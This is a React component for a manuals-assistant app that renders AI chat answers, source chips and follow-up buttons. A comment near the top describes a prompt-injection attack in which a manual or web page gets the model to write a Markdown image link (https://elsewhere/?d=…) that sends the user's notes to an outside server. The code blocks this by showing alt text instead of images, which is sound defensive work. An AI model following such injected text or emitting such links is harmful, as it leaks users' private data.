import { BookmarkIcon, BookOpenIcon, BrainIcon, GlobeIcon, RotateCcwIcon, ScanSearchIcon, StickyNoteIcon } from "lucide-react"
import { cn } from "@/lib/utils"
import { ThinkingAnswer } from "./ThinkingAnswer"
import type { ChatMessage, ChatSource } from "@/modules/knowledge/services/chatService"
import ReactMarkdown, { type Components } from "react-markdown"

/**
 * How an AI answer's Markdown is drawn: everything as usual, except that an
 * image is never an image (Codex review S6).
 *
 * A browser fetches an image's URL the moment it renders, with no tap. A
 * manual or a web snippet that talks the model into writing
 * `![x](https://elsewhere/?d=…)` would therefore send whatever the model put
 * in that address — the notes and warranty details in the same prompt — to a
 * stranger's server, and the app's CSP allows images from any https host.
 * Answers have no use for images (manual pages open in the app's own viewer),
 * so the alt text stands in the image's place and no request is ever made.
 * Links stay: following one takes a tap. Raw HTML is never rendered at all
 * (react-markdown's default; no rehype-raw here).
 */
const ANSWER_MARKDOWN: Components = {
  img: ({ alt }) => (alt ? <span>{alt}</span> : null),
}

/**
 * HH-28: "empty answers say so honestly." An answer that finished with no text
 * rendered as an empty bubble — a shape with nothing in it, which reads as the
 * app breaking rather than as "nothing matched". One calm line instead.
 */
export const EMPTY_ANSWER = "I couldn't find anything in your manuals for that."

function SourceChip({ source: s }: { source: ChatSource }) {
  const isWeb = s.source_type === "web"
  const isAi = s.source_type === "ai"
  // The household's own note (design/spares-and-notes.md): "Your note · House".
  const isNote = s.source_type === "note"

  const label = isAi
    ? "General knowledge"
    : isNote
      ? `Your note · ${s.item_name}`
      : isWeb
      ? (s.url ? new URL(s.url).hostname.replace(/^www\./, "") : s.item_name)
      : `${s.item_name}${s.title && s.title !== "Manual excerpt" ? ` — ${s.title}` : ""}`

  const chip = (
    <span
      className={cn(
        "inline-flex items-center gap-1 text-[0.75rem] rounded px-1.5 py-0.5 font-medium",
        isAi && "bg-[var(--hh-ai-soft)] text-[var(--hh-ai-ink)]",
        isWeb && "bg-[var(--hh-web-soft)] text-[var(--hh-web-ink)]",
        !isAi && !isWeb && "bg-primary/8 text-primary"
      )}
    >
      {isAi && <BrainIcon className="size-2.5 shrink-0" aria-hidden />}
      {isWeb && <GlobeIcon className="size-2.5 shrink-0" aria-hidden />}
      {isNote && <StickyNoteIcon className="size-2.5 shrink-0" aria-hidden />}
      {!isAi && !isWeb && !isNote && <BookOpenIcon className="size-2.5 shrink-0" aria-hidden />}
      {label}
    </span>
  )

  if (isWeb && s.url) {
    return (
      <a href={s.url} target="_blank" rel="noopener noreferrer" className="hit-44 hover:opacity-80 transition-opacity">
        {chip}
      </a>
    )
  }
  return chip
}

function shouldOfferWebSearch(message: ChatMessage): boolean {
  if (message.role !== "assistant" || message.isStreaming || message.isError) return false
  if (!message.content?.trim()) return false
  if (message.sources?.some((s) => s.source_type === "web")) return false
  return /not covered|doesn't cover|not in the manual|contact the manufacturer|general knowledge/i.test(
    message.content
  )
}

type ChatMessageBubbleProps = {
  message: ChatMessage
  precedingQuestion?: string
  /** Asks the PAGE to open its one save dialog for this answer. The bubble used
   *  to open a dialog of its own and hand the page `onSaved`, which opened the
   *  page's dialog too — two dialogs, and a second tap wrote the answer twice
   *  (audit H6). */
  onSaveFaq?: (question: string, answer: string, itemUnitId: string | null) => void
  onWebSearch?: (messageId: string) => void
  /** Ask a failed answer's question again, in place (HH-28). */
  onRetry?: (messageId: string) => void
  activeFilterType?: "all" | "item" | "room" | "category"
  activeFilterValue?: string
  /** No bubble, the full width, a size up (the open iPhone Duo's right side). */
  wide?: boolean
}

export function ChatMessageBubble({
  message,
  precedingQuestion,
  onSaveFaq,
  onWebSearch,
  onRetry,
  activeFilterType,
  activeFilterValue,
  wide = false,
}: ChatMessageBubbleProps) {
  const isUser = message.role === "user"
  /** Whitespace is not an answer — a finished bubble of blanks is an empty one. */
  const hasText = !!message.content?.trim()
  const offerWeb = !isUser && !message.isStreaming && !message.isError && hasText && !!onWebSearch && shouldOfferWebSearch(message)
  /** The item a save goes to: the one the answer was about, else the scope
   *  filter's item. The page falls back the same way. */
  const saveItemId =
    message.inferredItem?.item_unit_id ?? (activeFilterType === "item" ? activeFilterValue ?? null : null)

  // Sent, and not a word back yet.
  if (!isUser && message.isStreaming && !hasText) return <ThinkingAnswer web={message.fromWeb} />

  return (
    <>
      <div
        className={cn(
          "flex flex-col gap-1",
          isUser ? "items-end ml-auto max-w-[80%]" : wide ? "items-start w-full px-1" : "items-start max-w-[85%]"
        )}
      >
        <div
          className={cn(
            "rounded-2xl px-4 py-2.5",
            isUser
              ? "bg-foreground text-background rounded-2xl rounded-br-sm px-4 py-2.5"
              : wide ? "w-full rounded-none p-0" : "bg-card border border-border rounded-2xl rounded-bl-sm px-4 py-3 shadow-sm",
            message.isError && "text-destructive"
          )}
        >
          {hasText ? (
            <div className={cn(
              "break-words",
              wide && !isUser ? "text-base" : "text-sm",
              !isUser && "prose prose-sm max-w-none prose-p:my-1 prose-headings:my-2 prose-ul:my-1 prose-ol:my-1 prose-li:my-0 prose-blockquote:my-1 prose-blockquote:border-l-2 prose-blockquote:pl-3 prose-blockquote:text-muted-foreground dark:prose-invert",
              !isUser && wide && "prose-base prose-p:my-2 prose-li:my-1"
            )}>
              {isUser ? message.content : <ReactMarkdown components={ANSWER_MARKDOWN}>{message.content}</ReactMarkdown>}
              {message.isStreaming && (
                <span className="inline-block w-2 h-4 ml-0.5 bg-current animate-pulse align-middle" />
              )}
            </div>
          ) : !isUser && !message.isError ? (
            <p className="text-sm text-muted-foreground">{EMPTY_ANSWER}</p>
          ) : null}
        </div>
        {!isUser && message.isError && onRetry && (
          // HH-28: an answer that failed or stopped short unlocks the composer
          // AND offers the one thing worth doing next, beside the failure.
          <button
            type="button"
            onClick={() => onRetry(message.id)}
            className="hit-44 flex items-center gap-1.5 text-xs font-medium text-muted-foreground border border-border rounded-md px-2.5 py-1 hover:border-primary hover:text-primary hover:bg-primary/5 transition-colors mt-1"
          >
            <RotateCcwIcon className="size-3" aria-hidden />
            Try again
          </button>
        )}
        {!isUser && message.inferredItem && !message.isStreaming && (
          <div className="flex items-center gap-1 text-[0.75rem] text-[var(--hh-warn)] mt-1">
            <ScanSearchIcon className="size-3 shrink-0" aria-hidden />
            <span>About: <span className="font-medium">{message.inferredItem.display_name}</span></span>
          </div>
        )}
        {!isUser && message.sources && message.sources.length > 0 && (
          <div className="flex flex-wrap gap-1.5 items-center text-xs text-muted-foreground mt-2 pt-2 border-t border-border">
            <span className="text-muted-foreground">Sources:</span>
            {message.sources.map((s, i) => <SourceChip key={i} source={s} />)}
          </div>
        )}
        {/* A general answer (the home had nothing Ask could read — design/
            day-one-home.md, release B): say so in plain words, and how to get
            answers about their own equipment. */}
        {!isUser && !message.isStreaming && message.sources && message.sources.length > 0 && message.sources.every((s) => s.source_type === "ai" || s.source_type === "web") && message.sources.some((s) => s.source_type === "ai") && (
          <p className="mt-1.5 text-xs text-muted-foreground" data-testid="general-answer-note">
            Not from a manual. Snap a label to get answers about your own equipment.
          </p>
        )}
        {offerWeb && onWebSearch && (
            <button
              type="button"
              onClick={() => onWebSearch(message.id)}
              // Grows UP (into the answer above). "Save" sits right under it,
              // 8px away (the column's gap-1 plus Save's mt-1); each takes 2px
              // of that gap, so the two never meet whatever the spacing.
              className="hit-44-up [--hit-out:2px] flex items-center gap-1.5 text-xs font-medium text-[var(--hh-web-ink)] border border-[var(--hh-web-line)] rounded-md px-2.5 py-1 hover:bg-[var(--hh-web-soft)] transition-colors mt-1"
            >
              <GlobeIcon className="size-3" aria-hidden />
              Search the web for more
            </button>
          )}
        {!isUser &&
          !message.isStreaming &&
          !message.isError &&
          hasText &&
          onSaveFaq &&
          precedingQuestion !== undefined && (
            <button
              type="button"
              onClick={() => onSaveFaq(precedingQuestion, message.content, saveItemId)}
              // Grows DOWN into the 16px before the next message, and up only
              // 2px into the gap to "Search the web" when that shows.
              className="hit-44-down [--hit-out:2px] flex items-center gap-1.5 text-xs font-medium text-muted-foreground border border-border rounded-md px-2.5 py-1 hover:border-primary hover:text-primary hover:bg-primary/5 transition-colors mt-1"
            >
              <BookmarkIcon className="size-3" aria-hidden />
              {/* Plain words over our noun (audit 2026-10-15): where it goes
                  when we know; just "Save" when the dialog will ask. */}
              {saveItemId ? "Save to this item" : "Save"}
            </button>
          )}
      </div>
    </>
  )
}
